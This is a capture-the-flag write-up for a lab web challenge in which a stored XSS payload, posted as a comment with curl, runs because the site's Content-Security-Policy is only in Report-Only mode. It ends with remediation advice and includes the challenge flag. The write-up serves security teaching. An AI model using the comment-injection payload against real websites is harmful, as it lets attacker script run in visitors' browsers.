
# Starred — Stored XSS with CSP Report-Only Bypass

**Category:** Web Exploitation / Cross-Site Scripting (XSS)

**Flag:** `WEBVERSE{f658b7cc8e45812d30c11fa598600823}`

## 1. Overview

Starred is an astrophotography community where users can browse deep-sky images and leave comments.

The challenge involved a Stored Cross-Site Scripting (XSS) vulnerability combined with a misconfigured Content Security Policy (CSP).

The exploitation chain:

1. Identify unsafe HTML rendering in image comments.
2. Inject a JavaScript payload into a comment.
3. Discover that the CSP is configured in Report-Only mode.
4. Visit the affected image page in a real browser.
5. The browser executes the stored JavaScript and generates a CSP violation report.
6. The server processes the report, marks the session as solved, and reveals the flag.

## 2. Reconnaissance

The homepage listed several astrophotography images:

- Orion Nebula — `orion`
- Andromeda Galaxy — `andromeda`
- Pillars of Creation — `pillars`
- Whirlpool Galaxy — `whirlpool`
- Horsehead Nebula — `horsehead`
- Ring Nebula — `ring`
- Pleiades — `pleiades`
- Crab Nebula — `crab`

Each image had a dedicated detail page:

```text
/image.php?id=orion
```

The image detail page contained:

- Image acquisition details
- A comment submission form
- Existing comments
- `/static/js/poll.js`

### 2.1 Checking the Challenge Status

I initially checked the status endpoint:

```bash
curl -s https://bdd0f0b4-8469-starred-b59bc.mystery-challenges.webverselabs-pro.com/__status.php
```

Response:

```json
{
  "solved": false,
  "flag": null
}
```

### 2.2 Inspecting the Polling Script

The JavaScript file `/static/js/poll.js` periodically queried `/__status.php`:

```javascript
fetch("/__status.php", { credentials: "include" })
  .then(function (r) { return r.json(); })
  .then(function (d) {
    if (d && d.solved && d.flag) reveal(d.flag);
  });
```

When the challenge was solved, the page displayed a banner containing:

```text
Contributor badge unlocked.
Your private uploader token: WEBVERSE{...}
```

This indicated that the flag would be revealed through the session-specific status endpoint after the intended browser-side interaction.

## 3. Vulnerability One — Stored XSS in Comments

The image detail page contained a comment form:

```html
<form method="post" action="/image.php?id=orion">
  <textarea name="comment"></textarea>
  <button type="submit">Post comment</button>
</form>
```

The page also contained the following comment-rendering code:

```html
<!-- comment bodies are rendered as-is so members can embed formatting -->
<div class="st-cm__body">[comment]</div>
```

This suggested that user-submitted comments were inserted directly into the HTML without proper encoding.

### 3.1 Testing the XSS

I submitted a test payload:

```bash
BASE=https://bdd0f0b4-8469-starred-b59bc.mystery-challenges.webverselabs-pro.com

curl -s -b cookies.txt -c cookies.txt \
  -X POST \
  --data-urlencode 'comment=<script>alert(1)</script>testxss123' \
  "$BASE/image.php?id=orion"
```

The comment appeared verbatim in the page source:

```html
<div class="st-cm__body"><script>alert(1)</script>testxss123</div>
```

This confirmed Stored XSS: the payload was saved on the server and inserted into the page whenever the affected image was viewed.

## 4. Vulnerability Two — CSP in Report-Only Mode

The application returned the following response header:

```http
Content-Security-Policy-Report-Only: default-src 'self'; script-src 'self'; style-src 'self'; font-src 'self'; img-src 'self' data:; base-uri 'none'; form-action 'self'; report-uri /__csp-report.php
```

The important detail was the header name:

```http
Content-Security-Policy-Report-Only
```

Although the policy specified:

```text
script-src 'self'
```

which would normally prevent inline JavaScript execution under an enforced CSP, Report-Only mode does not block violations.

Instead, it reports them.

When the stored script was executed in Chromium, the browser console showed a CSP violation similar to:

```text
Executing inline script violates the following
Content Security Policy directive 'script-src 'self''.

The policy is report-only, so the violation has been logged
but no further action has been taken.
```

Therefore, the browser:

1. Executed the inline JavaScript.
2. Generated a CSP violation report.
3. Sent the report to `/__csp-report.php`.

The application processed the report and used it to mark the current session as solved.

## 5. Exploitation

### 5.1 Obtain a Session Cookie

First, I initialized a session:

```bash
BASE=https://bdd0f0b4-8469-starred-b59bc.mystery-challenges.webverselabs-pro.com

curl -s -c cookies.txt -b cookies.txt "$BASE/" > /dev/null
```

### 5.2 Submit the Stored XSS Payload

I submitted the following comment:

```bash
curl -s -b cookies.txt -c cookies.txt \
  -X POST \
  --data-urlencode 'comment=<script>alert(1)</script>' \
  "$BASE/image.php?id=orion"
```

The payload was stored in the Orion Nebula image's comments.

### 5.3 Trigger the Payload in a Browser

Next, I opened the affected image page in a real browser:

```text
https://bdd0f0b4-8469-starred-b59bc.mystery-challenges.webverselabs-pro.com/image.php?id=orion
```

The `alert(1)` payload executed, confirming JavaScript execution in the site's origin.

The browser also generated a CSP Report-Only violation report and sent it to:

```text
/__csp-report.php
```

After the report was processed, the session was marked as solved.

### 5.4 Retrieve the Flag

The polling script detected the solved state and revealed the banner:

```html
<div id="wv-solve" class="st-solve">
  <strong>Contributor badge unlocked.</strong>
  Your private uploader token:
  <code>WEBVERSE{f658b7cc8e45812d30c11fa598600823}</code>
</div>
```

**Final Flag:**

```text
WEBVERSE{f658b7cc8e45812d30c11fa598600823}
```

## 6. Important Observation

Simply submitting the payload using `curl` was not enough to retrieve the flag.

`curl` can submit and retrieve HTTP requests, but it does not execute JavaScript or automatically generate browser CSP violation reports.

A real browser visit was required to trigger the stored script and generate the report.

This behavior was also verified using headless Chromium/Selenium by dismissing the JavaScript alerts and reading the `#wv-solve` element.

## 7. Root Cause

The challenge resulted from two security weaknesses:

1. **Unsafe HTML Rendering:** Comment bodies were rendered as raw HTML instead of being encoded or sanitized.
2. **CSP Report-Only Configuration:** The intended CSP policy was not enforced, allowing inline scripts to execute despite violating `script-src 'self'`.

The application also relied on client-generated CSP reports to trigger its challenge completion logic.

## 8. Remediation

- Encode comment output using `htmlspecialchars(..., ENT_QUOTES, 'UTF-8')` or the framework equivalent.
- If limited HTML formatting is required, use a strict allowlist-based HTML sanitizer.
- Replace `Content-Security-Policy-Report-Only` with an enforcing `Content-Security-Policy` header after testing.
- Use CSP nonces or hashes for legitimate inline scripts.
- Avoid treating client-generated CSP reports as trusted proof of security-sensitive events.
- Validate and monitor CSP reports without allowing them to directly authorize sensitive state changes.

## 9. Key Takeaway

This challenge demonstrates how Stored XSS can remain exploitable even when a CSP policy appears to restrict inline scripts.

The critical mistake was using a Report-Only policy instead of an enforcing CSP. The browser reported the violation but still executed the injected JavaScript.

The combination of unsafe comment rendering and a non-enforcing CSP allowed the stored payload to execute and trigger the challenge's session-based flag disclosure mechanism.
